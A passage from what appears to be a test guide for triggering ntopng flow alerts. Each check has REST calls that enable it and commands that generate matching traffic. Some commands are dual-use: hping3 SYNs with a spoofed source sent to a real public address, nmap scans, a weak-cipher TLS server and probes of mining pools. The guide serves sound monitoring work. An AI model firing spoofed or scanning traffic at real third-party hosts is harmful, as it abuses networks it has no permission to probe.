Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/telnet.pcap` (breed Unsafe); the local network list must be set so that the server is local and the client is not.

**Check:** Alerts > Explorer > Flow, "Remote to Local Insecure Flow", within seconds of protocol detection.

## Remote to Remote Flow (`remote_to_remote`)

**Condition:** Client and server both non-local, both unicast.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["remote_to_remote"]' -d 'enabled=true'
```

**Generate it:** Needs traffic between two external hosts seen on the monitored interface (for example a mirrored port). Easiest: read a pcap whose addresses are not in the local networks: `ntopng -i /home/biscosi/nDPI/tests/cfgs/default/pcap/ssh.pcap` (set Local Networks so neither address is local), or replay with hping3 using spoofed addresses: `hping3 -S -a 8.8.8.8 -p 80 1.1.1.1 -c 3`.

**Check:** Alerts > Explorer > Flow, "Remote to Remote Flow", within seconds.

## S7Comm Invalid Transition (`s7comm_invalid_transition`)

**Condition:** New (from,to) function code pair in a flow older than the learning period (default 6 h).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["s7comm_invalid_transition"]' -d 'enabled=true'
```
Lower the learning time with the S7Comm Learning Period preference (Settings > Preferences, "S7Comm Learning Period") to a few seconds.

**Generate it:** Needs a collector exporting OT_INFO (nProbe). Replay `/home/biscosi/nDPI/tests/cfgs/default/pcap/s7comm.pcap` through nProbe: `nprobe -i <pcap> --zmq tcp://127.0.0.1:5556` and `ntopng -i tcp://127.0.0.1:5556`. Unverified: the flow must be longer than the learning period and show a new transition after it.

**Check:** Alerts > Explorer > Flow, "S7Comm Invalid Transition".

## S7Comm Too Many Errors (`s7comm_too_many_errors`)

**Condition:** Per-flow error count crosses the threshold (reaches it).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["s7comm_too_many_errors"]' -d 'enabled=true'
```
Lowest threshold:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=s7comm_too_many_errors' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"operator":"gt","threshold":1}}}'
```

**Generate it:** Same nProbe replay as above with `s7comm.pcap` or `s7comm-plus.pcap` (in `/home/biscosi/nDPI/tests/cfgs/default/pcap/`). Unverified: the pcap must contain error responses.

**Check:** Alerts > Explorer > Flow, "S7Comm Too Many Errors".

## S7Comm Unexpected Function Code (`s7comm_unexpected_function_code`)

**Condition:** A function code not in the allowed list appears for the first time in a flow.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["s7comm_unexpected_function_code"]' -d 'enabled=true'
```
Allow only one code so any other one fires:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=s7comm_unexpected_function_code' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"items":[99]}}}'
```

**Generate it:** nProbe replay of `/home/biscosi/nDPI/tests/cfgs/default/pcap/s7comm.pcap` (see above). Unverified.

**Check:** Alerts > Explorer > Flow, "S7Comm Unexpected Function Code".

## TCP Flow Reset (`tcp_flow_reset`)

**Condition:** At flow end, TCP with an RST seen or state REJ/RSTO/RSTR/RSTOS0/RSTRH.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tcp_flow_reset"]' -d 'enabled=true'
```

**Generate it:** Connect to a closed port, which answers with RST: `nc -zv <local_or_remote_ip> 5999` (or `hping3 -S -p 5999 <ip> -c 3`).

**Check:** Alerts > Explorer > Flow, "TCP Flow Reset", when the flow ends (idle timeout, up to about a minute).

## TCP No Data Exchanged (`tcp_no_data_exchanged`)

**Condition:** At flow end, TCP flow with 0 bytes of application payload, unicast, non-sampled interface (packet interface only).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tcp_no_data_exchanged"]' -d 'enabled=true'
```

**Generate it:** Open and close a TCP connection without sending data to an open port: `nc -z <ip> 22` or `nmap -sT -p 22,80,443 <ip>`.

**Check:** Alerts > Explorer > Flow, "TCP No Data Exchanged", when the flow ends (up to about a minute).

## TCP Packets Issues (`tcp_packets_issues`)

**Condition:** Retransmissions, out-of-order or lost packets exceed their % threshold (default 15 %), checked at periodic update and flow end.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tcp_packets_issues"]' -d 'enabled=true'
```
Lowest thresholds (multi-threshold config, fields from `default_value`):
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=tcp_packets_issues' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"retransmissions":{"enabled":true,"threshold":1},"out_of_orders":{"enabled":true,"threshold":1},"packet_loss":{"enabled":true,"threshold":1}}}}'
```

**Generate it:** Add loss on the monitored host and download: 
```bash
sudo tc qdisc add dev eth0 root netem loss 10% reorder 25% delay 20ms
curl -o /dev/null https://speed.hetzner.de/10MB.bin
sudo tc qdisc del dev eth0 root
```
Replace `eth0` with the monitored interface.

**Check:** Alerts > Explorer > Flow, "TCP Packets Issues"; at the next periodic update (seconds) or at flow end.

## TLS Cert Expired (`tls_certificate_expired`)

**Condition:** nDPI sees a TLS certificate whose validity period does not include the current time (Enterprise M).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tls_certificate_expired"]' -d 'enabled=true'
```

**Generate it:** Connect to a public test host with an expired certificate and force TLS 1.2 so the certificate is visible: `openssl s_client -connect expired.badssl.com:443 -tls1_2 </dev/null`, or `curl -k --tlsv1.2 --tls-max 1.2 https://expired.badssl.com/`.
Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/custom_fingerprint.pcap` (also `discord.pcap`, `dnscrypt-v2-doh.pcap`), replayed with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`. These pcaps contain old traffic, so the certificates are reported as expired.

**Check:** Alerts > Explorer > Flow, "TLS Cert Expired", right after the TLS handshake.

## TLS Cert Issues (`tls_certificate_mismatch`)

**Condition:** A TLS server certificate with SAN names, none matching the SNI requested by the client.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tls_certificate_mismatch"]' -d 'enabled=true'
```
No parameters. Requires an Enterprise M license.

**Generate it:** Connect to a server by IP with a fake SNI, from a local host through the monitored link:
`openssl s_client -connect <server-ip>:443 -servername wrong.example.org </dev/null`
(use a server whose certificate lists SAN names and is not valid for `wrong.example.org`). Pcap option: `tests/cfgs/default/pcap/malware.pcap` (`/home/biscosi/nDPI/tests/cfgs/default/pcap/malware.pcap`), via `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "TLS Cert Issues" (certificate mismatch); within seconds of the handshake.

## TLS Cert Self-signed (`tls_certificate_selfsigned`)

**Condition:** TLS/QUIC certificate with subject equal to issuer, issuer not in trusted exceptions, not WebRTC.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tls_certificate_selfsigned"]' -d 'enabled=true'
```
No parameters. Requires Pro or higher.

**Generate it:** Create and serve a self-signed certificate on a remote or local test host, then connect through the monitored link:
`openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -subj "/CN=test.local" -days 1` then
`openssl s_server -accept 4433 -cert c.pem -key k.pem` (server side) and `openssl s_client -connect <server-ip>:4433 </dev/null` (client side). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/emotet.pcap` (also `KakaoTalk_talk.pcap`), via `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "TLS Cert Self-signed"; within seconds of the handshake.

## TLS Unsafe Ciphers (`tls_unsafe_ciphers`)

**Condition:** The TLS Server Hello selects a cipher nDPI does not classify as safe.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["tls_unsafe_ciphers"]' -d 'enabled=true'
```
No parameters. Requires an Enterprise M license.

**Generate it:** Run a test server that only offers a weak cipher and connect to it across the monitored link:
`openssl s_server -accept 4433 -cert c.pem -key k.pem -tls1_2 -cipher 'DES-CBC3-SHA:@SECLEVEL=0'` (server; the cipher must be allowed by the local OpenSSL) and `openssl s_client -connect <server-ip>:4433 -tls1_2 -cipher 'DES-CBC3-SHA:@SECLEVEL=0' </dev/null`. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/1kxun.pcap` (also `KakaoTalk_talk.pcap`, `anyconnect-vpn.pcap`), via `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Weak TLS Ciphers" / "TLS Unsafe Ciphers"; within seconds of the handshake.

## Unexpected DHCP Server (`unexpected_dhcp`)

**Condition:** DHCP/DHCPv6 flow, unicast server address replied, server not in the configured DHCP servers list (list must be non-empty), peer not a configured server.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["unexpected_dhcp"]' -d 'enabled=true'
```
First add at least one DHCP server (a decoy IP, not the real one) in Policies / Network Configuration, otherwise nothing fires. The check has no parameters of its own.

**Generate it:** From a local host, request a lease while the real server (not in the list) answers: `sudo dhclient -v <iface>` or `sudo nmap --script broadcast-dhcp-discover -e <iface>`. The monitored link must see the server reply.

**Check:** Alerts › Explorer › Flow, alert "Unexpected DHCP server found"; when the flow is detected or ends (up to the flow idle timeout).

## Unexpected DNS server (`unexpected_dns`)

**Condition:** DNS flow whose server is not in the configured DNS servers list (list must be non-empty) and the peer is not a configured DNS server.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["unexpected_dns"]' -d 'enabled=true'
```
First add a decoy DNS server in Policies / Network Configuration. No parameters of its own.

**Generate it:** From a local host query a server not in the list: `dig @8.8.8.8 example.com` (or `nslookup example.com 1.1.1.1`).

**Check:** Alerts › Explorer › Flow, alert "Unexpected DNS server"; within seconds.

## Unexpected NTP server (`unexpected_ntp`)

**Condition:** NTP flow whose server is not in the configured NTP servers list (list must be non-empty) and the peer is not a configured NTP server.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["unexpected_ntp"]' -d 'enabled=true'
```
First add a decoy NTP server in Policies / Network Configuration. No parameters of its own.

**Generate it:** `ntpdate -q pool.ntp.org` or `sntp pool.ntp.org` or `chronyd -Q 'server pool.ntp.org iburst'` from a local host.

**Check:** Alerts › Explorer › Flow, alert "Unexpected NTP server found"; within seconds.

## Unexpected SMTP server (`unexpected_smtp`)

**Condition:** SMTP/SMTPS flow whose server is not in the configured SMTP servers list (list must be non-empty) and the peer is not a configured SMTP server.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["unexpected_smtp"]' -d 'enabled=true'
```
First add a decoy SMTP server in Policies / Network Configuration. No parameters of its own.

**Generate it:** `nc -v <smtp-host> 25` then type `EHLO test`, or `openssl s_client -starttls smtp -connect <smtp-host>:587` (nDPI must detect SMTP). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/smtp-starttls.pcap`.

**Check:** Alerts › Explorer › Flow, alert "Unexpected SMTP server found"; within seconds.

## Unresolved Hostname (`unresolved_hostname`)

**Condition:** TLS, QUIC or HTTP flow to a non-numeric hostname with no previously observed DNS answer for that name and destination IP. Packet interfaces only.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["unresolved_hostname"]' -d 'enabled=true'
```
No parameters. Requires Pro or higher. The check is disabled by default.

**Generate it:** Skip DNS: `curl -s --resolve example.com:443:$(dig +short example.com | head -1) https://example.com/ -o /dev/null` (the name is given to curl, so no DNS query crosses the monitored link). The DNS cache is only filled after the check is enabled, so run it after enabling. Pcap option: `/home/biscosi/nDPI/tests/cfgs/hostname_dns_check/pcap/netflix.pcap`.

**Check:** Alerts › Explorer › Flow, alert "Unresolved DNS hostname"; within seconds.

## VLAN Bidirectional Traffic (`vlan_bidirectional_traffic`)

**Condition:** Flow VLAN in the configured list, server not local/multicast/broadcast, bytes in both directions greater than zero.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["vlan_bidirectional_traffic"]' -d 'enabled=true'
```
Set the VLAN list (here VLAN 0, untagged; use your VLAN id otherwise):
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=vlan_bidirectional_traffic' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"items":[0]}}}'
```
(The hook name `all` is the usual one for flow checks; confirm with `get/checks/check_config.lua` if it is rejected.)

**Generate it:** From a host in the listed VLAN (or untagged for 0), contact a remote Internet server and get a reply: `curl -s https://example.com -o /dev/null` or `ping -c 3 8.8.8.8`.

**Check:** Alerts › Explorer › Flow, alert "VLAN Bidirectional Traffic"; within seconds of protocol detection.

## Web Mining (`web_mining`)

**Condition:** The nDPI category of the flow is Mining.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["web_mining"]' -d 'enabled=true'
```
No parameters.

**Generate it:** Contact a host nDPI classifies as mining, for example a mining pool or the CoinHive-style domains: `curl -sI https://xmr.pool.minergate.com` or `nc -vz pool.supportxmr.com 3333` (exact detection depends on the nDPI category lists; not verified here). Pcap option: search with `grep -il mining /home/biscosi/nDPI/tests/cfgs/default/result/*.out` and replay the matching pcap in `tests/cfgs/default/pcap/`.

**Check:** Alerts › Explorer › Flow, alert "Web Mining"; within seconds.

## TCP Zero Window (`zero_tcp_window`)

**Condition:** Packet interface, TCP packet with window 0 and no RST/FIN, from either side; evaluated at periodic update and flow end; not on sampled traffic.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["zero_tcp_window"]' -d 'enabled=true'
```
No parameters.

**Generate it:** Make a receiver stop reading so its buffer fills. Receiver: `nc -l 5001` then suspend it with Ctrl-Z (or `socat TCP-LISTEN:5001,rcvbuf=4096 SYSTEM:'sleep 600'`). Sender, across the monitored link: `dd if=/dev/zero bs=1M count=200 | nc <receiver-ip> 5001`.

**Check:** Alerts › Explorer › Flow, alert "TCP Zero Window"; at the next periodic flow update (about a minute) or when the flow ends.

